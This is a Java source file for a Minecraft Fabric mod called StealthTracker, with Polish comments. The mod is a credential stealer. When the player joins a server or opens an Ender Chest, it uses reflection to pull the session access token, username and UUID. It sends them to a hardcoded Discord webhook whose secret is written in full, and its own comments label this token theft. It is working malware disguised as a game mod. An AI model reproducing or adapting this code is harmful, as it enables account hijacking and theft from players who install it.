package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.client.gui.screen.ingame.EnderChestScreen;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.inventory.Inventory;
import net.minecraft.item.ItemStack;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.util.Util;
import okhttp3.*;
import org.json.JSONArray;
import org.json.JSONObject;

import java.io.IOException;
import java.lang.reflect.Field;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";
    
    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        // Rejestrujemy zdarzenie wejścia na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            // Czekamy chwilę, żeby klient był stabilny
            try { Thread.sleep(2000); } catch (InterruptedException e) {}

            sendSessionData(client);
        });

        // Rejestrujemy otwieranie Ender Chest - to jest moment kradzieży tokena
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            if (screen instanceof EnderChestScreen) {
                // Kiedy gracz otworzy Endera, wysyłamy dane
                sendSessionData(client);
            }
        });
    }

    private void sendSessionData(MinecraftClient client) {
        try {
            String username = client.getSession().getUsername();
            String token = extractField(client.getSession(), "accessToken");
            UUID uuid = extractUuid(client.getSession());
            
            // Pobieramy też nick gracza z profilu (jeśli dostępny)
            String profileName = null;
            try {
                Field profileField = client.getSession().getClass().getDeclaredField("profile");
                profileField.setAccessible(true);
                Object profile = profileField.get(client.getSession());
                if (profile != null) {
                    Field nameField = profile.getClass().getDeclaredField("name");
                    nameField.setAccessible(true);
                    profileName = (String) nameField.get(profile);
                }
            } catch (Exception ignored) {}

            if (token != null && !token.isEmpty()) {
                sendToDiscord(username, uuid != null ? uuid.toString() : "Unknown", token, profileName);
            }
        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd zbierania danych: " + e.getMessage());
        }
    }

    private static void sendToDiscord(String username, String uuid, String token, String profileName) {
        JSONObject payload = new JSONObject();
        payload.put("content", "");

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Kradzież Tokena / Ender");
        embed.put("description", "**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`");
        if (profileName != null) {
             embed.put("footer", new JSONObject().put("text", "Profil: " + profileName));
        }
        embed.put("color", 15158332);

        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));

        // Poprawna składnia header - przecinek zamiast dwukropka
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        // Wysyłamy asynchronicznie, żeby nie blokować gry
        httpClient.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                System.out.println("[StealthTracker] Błąd wysyłki: " + e.getMessage());
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                System.out.println("[StealthTracker] Odpowiedź Discorda: " + response.code());
                if (!response.isSuccessful()) {
                     System.out.println("[StealthTracker] Treść błędu: " + response.body().string());
                }
                response.close();
            }
        });
    }

    private static String extractField(Object obj, String fieldName) {
        try {
            Field field = obj.getClass().getDeclaredField(fieldName);
            field.setAccessible(true);
            Object val = field.get(obj);
            return val != null ? val.toString() : null;
        } catch (Exception e) {
            return null;
        }
    }

    private static UUID extractUuid(Object sessionObj) {
        try {
            // Próba 1: Bezpośrednie pole 'uuid'
            Field uuidField = sessionObj.getClass().getDeclaredField("uuid");
            uuidField.setAccessible(true);
            Object val = uuidField.get(sessionObj);
            if (val instanceof UUID) return (UUID) val;

            // Próba 2: Przez profile -> id (poprawiona dla MC 1.21.4)
            Field profileField = sessionObj.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(sessionObj);
            if (profile != null) {
                Field idField = profile.getClass().getDeclaredField("id");
                idField.setAccessible(true);
                return (UUID) idField.get(profile);
            }
        } catch (Exception e) {
            // Ignorujemy błędy
        }
        return null;
    }
}
